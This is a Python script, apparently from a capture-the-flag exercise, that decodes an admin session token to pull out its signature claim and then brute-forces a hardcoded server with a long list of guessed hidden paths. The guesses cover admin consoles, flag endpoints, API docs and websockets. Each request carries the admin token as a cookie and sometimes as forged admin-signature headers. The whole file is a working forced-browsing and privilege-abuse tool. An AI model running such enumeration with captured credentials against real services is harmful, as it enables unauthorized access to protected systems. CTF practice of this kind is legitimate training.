import sys,time,json,base64,urllib.request,urllib.error
B="http://20.207.193.56:8796"
TOK=open('/home/thinh/ctf/bypassctf/scratch/72/admin_token.txt').read().strip()
claims=json.loads(base64.urlsafe_b64decode(TOK.split('.')[1]+'='*(-len(TOK.split('.')[1])%4)))
ADMSIG=claims.get("adm_sig","")
SEED="c33cf4a323e5043fd359e84015fa9fa3"; REL="continuum-2026.12-ga"; PART="renderer-preview-seed"
paths=[]
for w in ["floor","trading-floor","bunker","command-post","bridge","captain-bridge","cic","eoc","white-house","situation","conclave","tribunal","court","bench","judge","hall","great-hall","main-hall","inner-chamber","sanctum-sanctorum","backstage","green-room","stage","booth","control-booth","master-station","datacenter","data-center","noc","security-operations-center","network-operations-center","mission-control","launch-room","moon-room","incident","incidents","oncall","on-call","upstreams","incident-console","ops-console","operator-console","admin-console","decision-hall","hall-of-decisions","great-room","main-room","inner-room","war-room","warroom","boardroom","adhoc","ad-hoc","roundtable","round-table","round-table-room","roundtable-room","synod","assembly","moot","council","parliament","senate","cabinet","situationroom","commandcenter","controlcenter"]:
    paths.append("/"+w)
for pre in ["/continuum","/continuum-edge","/continuum-orchestrator","/api/continuum","/api/v1/continuum"]:
    for sub in ["","/room","/decisions","/backoffice","/admin","/flag","/control-room","/boardroom","/health","/config"]:
        paths.append(pre+sub)
derived=[SEED,REL,PART]
for d in derived:
    for pre in ["/room/","/decisions/","/backoffice/","/admin/","/r/","/d/"]:
        paths.append(pre+d)
for d in derived:
    paths.append("/"+d)
for w in ["room","decisions","backoffice","admin","boardroom","warroom","control-room","situation-room","command-center","flag","dump","state","status"]:
    paths.append("/api/"+w+"?adm_sig="+ADMSIG)
paths += ["/docs","/api/docs","/swagger","/swagger.json","/swagger-ui","/swagger-ui/","/openapi.json","/api/openapi.json","/api/swagger.json","/redoc","/graphql","/graphiql","/api/graphql","/v1/graphql","/ws","/ws/","/websocket","/socket.io/","/socket.io/?EIO=4&transport=polling","/sockjs/info","/events","/stream","/sse","/api/events","/api/stream","/api/sse","/api/ws","/api/socket","/socket","/sockjs"]
paths=list(dict.fromkeys(paths))
print("total",len(paths),flush=True)
def get(path, headers):
    req=urllib.request.Request(B+path, headers=headers)
    try:
        with urllib.request.urlopen(req, timeout=10) as r: return r.status, r.read(400)
    except urllib.error.HTTPError as e: return e.code, e.read(400)
    except Exception as e: return -1, str(e)[:100].encode()
for p in paths:
    st,body=get(p, {"Cookie":"ct_session="+TOK})
    if st!=404 and b"404 Not Found" not in body and st!=-1:
        print("HIT",st,p,len(body),body[:200],flush=True)
    time.sleep(0.7)
print("=== X-Admin-Sig header tests ===",flush=True)
for p in ["/room","/decisions","/backoffice","/admin","/boardroom","/warroom","/control-room","/situation-room","/command-center","/flag","/api/room","/api/decisions","/api/backoffice","/api/admin","/api/flag"]:
    for hn in ["X-Admin-Sig","X-Adm-Sig"]:
        st,body=get(p, {"Cookie":"ct_session="+TOK, hn:ADMSIG})
        if st!=404 and b"404 Not Found" not in body and st!=-1:
            print("HDRHIT",hn,st,p,len(body),body[:200],flush=True)
        time.sleep(0.5)
print("DONE")
